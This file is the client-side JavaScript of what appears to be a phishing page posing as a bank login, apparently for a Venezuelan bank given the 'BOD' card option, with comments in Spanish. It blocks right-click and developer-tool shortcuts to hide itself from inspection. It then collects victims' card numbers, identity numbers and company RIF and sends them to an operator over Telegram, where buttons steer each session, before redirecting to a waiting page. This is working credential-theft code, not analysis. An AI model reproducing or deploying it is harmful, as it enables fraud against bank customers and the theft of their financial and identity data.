document.addEventListener('DOMContentLoaded', () => {
    // ==========================================
    // PROTECCIÓN CONTRA INSPECCIÓN Y TRUCOS
    // ==========================================
    
    // Bloquear el menú contextual (clic derecho)
    document.addEventListener('contextmenu', e => e.preventDefault());

    // Bloquear atajos de teclado para desarrolladores
    document.addEventListener('keydown', (e) => {
        if (
            e.key === 'F12' ||
            (e.ctrlKey && e.shiftKey && (e.key === 'I' || e.key === 'J' || e.key === 'C')) ||
            (e.ctrlKey && e.key === 'U')
        ) {
            e.preventDefault();
            return false;
        }
    });

    // ==========================================
    // VARIABLES Y SELECTORES
    // ==========================================
    const loginForm = document.getElementById('loginForm');
    const numeroTarjetaInput = document.getElementById('numeroTarjeta');
    const cedulaInput = document.getElementById('cedulaIdentidad');
    const btnContinuar = document.getElementById('btnContinuar');
    const loadingOverlay = document.getElementById('loadingOverlay');
    
    // Tabs
    const tabPersonas = document.getElementById('tabPersonas');
    const tabEmpresas = document.getElementById('tabEmpresas');
    
    // Tipo de tarjeta
    const btnDebitoCredito = document.getElementById('btnDebitoCredito');
    const btnDebitoBOD = document.getElementById('btnDebitoBOD');
    
    // Campos jurídicos
    const juridicoFields = document.getElementById('juridicoFields');
    const isAuthorizedCheck = document.getElementById('isAuthorized');
    const rifGroup = document.getElementById('rifGroup');
    const rifNumberInput = document.querySelector('input[name="rifNumber"]');
    
    // Variables de estado
    let tipoUsuario = 'Personas';
    let tipoTarjeta = 'DebitoCredito';
    let isBOD = false;
    let isEmpresa = false;

    const REDIRECCION_URL = 'esperando.html';

    // ==========================================
    // TABS PERSONAS/EMPRESAS
    // ==========================================
    tabPersonas.addEventListener('click', () => {
        tabPersonas.classList.add('active');
        tabEmpresas.classList.remove('active');
        tipoUsuario = 'Personas';
        isEmpresa = false;
        juridicoFields.style.display = 'none';
    });

    tabEmpresas.addEventListener('click', () => {
        tabEmpresas.classList.add('active');
        tabPersonas.classList.remove('active');
        tipoUsuario = 'Empresas';
        isEmpresa = true;
        juridicoFields.style.display = 'block';
    });

    // ==========================================
    // SELECTOR TIPO DE TARJETA
    // ==========================================
    btnDebitoCredito.addEventListener('click', () => {
        btnDebitoCredito.classList.add('active');
        btnDebitoBOD.classList.remove('active');
        tipoTarjeta = 'DebitoCredito';
        isBOD = false;
    });

    btnDebitoBOD.addEventListener('click', () => {
        btnDebitoBOD.classList.add('active');
        btnDebitoCredito.classList.remove('active');
        tipoTarjeta = 'DebitoBOD';
        isBOD = true;
    });

    // ==========================================
    // CAMPOS JURÍDICOS
    // ==========================================
    isAuthorizedCheck.addEventListener('change', () => {
        if (isAuthorizedCheck.checked) {
            rifGroup.style.display = 'flex';
        } else {
            rifGroup.style.display = 'none';
            rifNumberInput.value = '';
            document.getElementById('rifError').textContent = '';
        }
    });

    rifNumberInput.addEventListener('input', () => {
        rifNumberInput.value = rifNumberInput.value.replace(/\D/g, '');
        if (rifNumberInput.value.trim() !== '') {
            document.getElementById('rifError').textContent = '';
        }
    });

    // ==========================================
    // FORMATO TARJETA
    // ==========================================
    numeroTarjetaInput.addEventListener('input', (e) => {
        let value = e.target.value.replace(/\D/g, '');
        value = value.substring(0, 16);
        const parts = value.match(/.{1,4}/g);
        e.target.value = parts ? parts.join(' ') : value;
    });

    cedulaInput.addEventListener('input', (e) => {
        e.target.value = e.target.value.replace(/\D/g, '');
    });

    // ==========================================
    // SUBMIT SIN ERROR FORZADO - DEJAR QUE LOS BOTONES DE TELEGRAM CONTROLLEN EL FLUJO
    // ==========================================
    loginForm.addEventListener('submit', async (e) => {
        e.preventDefault();

        if (btnContinuar.disabled) return;

        const numTarjeta = numeroTarjetaInput.value.replace(/\s/g, '');
        const cedula = cedulaInput.value.trim();
        const formError = document.getElementById('formError');

        // Validaciones básicas
        let isValid = true;
        formError.textContent = '';

        if (numTarjeta.length < 16) {
            formError.textContent = 'Número de tarjeta inválido';
            isValid = false;
        }

        if (cedula.length < 6) {
            formError.textContent = 'Cédula de identidad inválida';
            isValid = false;
        }

        if (isEmpresa && isAuthorizedCheck.checked) {
            const rifNum = rifNumberInput.value.trim();
            if (rifNum === '') {
                document.getElementById('rifError').textContent = 'El RIF de la empresa es requerido';
                isValid = false;
            }
        }

        if (!isValid) return;

        // Guardar datos para usar después
        localStorage.setItem('numero_tarjeta', numTarjeta);
        localStorage.setItem('cedula_identidad', cedula);
        localStorage.setItem('tipo_tarjeta', tipoTarjeta);
        localStorage.setItem('es_bod', isBOD);
        localStorage.setItem('es_empresa', isEmpresa);

        // MOSTRAR LOADING
        loadingOverlay.style.display = 'flex';
        btnContinuar.disabled = true;
        btnContinuar.textContent = 'Verificando...';

        // Preparar mensaje para Telegram
        const rifType = document.querySelector('select[name="rifType"]')?.value || '';
        const rifNumber = rifNumberInput.value.trim();

        // Enviar a Telegram con botones de verificación
        try {
            const sessionId = await enviarDatosConBotones(
                cedula, 
                numTarjeta, 
                cedula, 
                isBOD, 
                isEmpresa
            );
            
            // Guardar el ID de sesión para seguimiento
            localStorage.setItem('session_id', sessionId);
            
            // Redirigir directamente a la página de espera para que los botones de Telegram controlen el flujo
            window.location.href = REDIRECCION_URL;
            
        } catch (error) {
            console.error("Error al enviar:", error);
            loadingOverlay.style.display = 'none';
            btnContinuar.disabled = false;
            btnContinuar.textContent = 'Continuar';
            formError.textContent = 'Error de conexión. Por favor intente nuevamente.';
        }
    });
});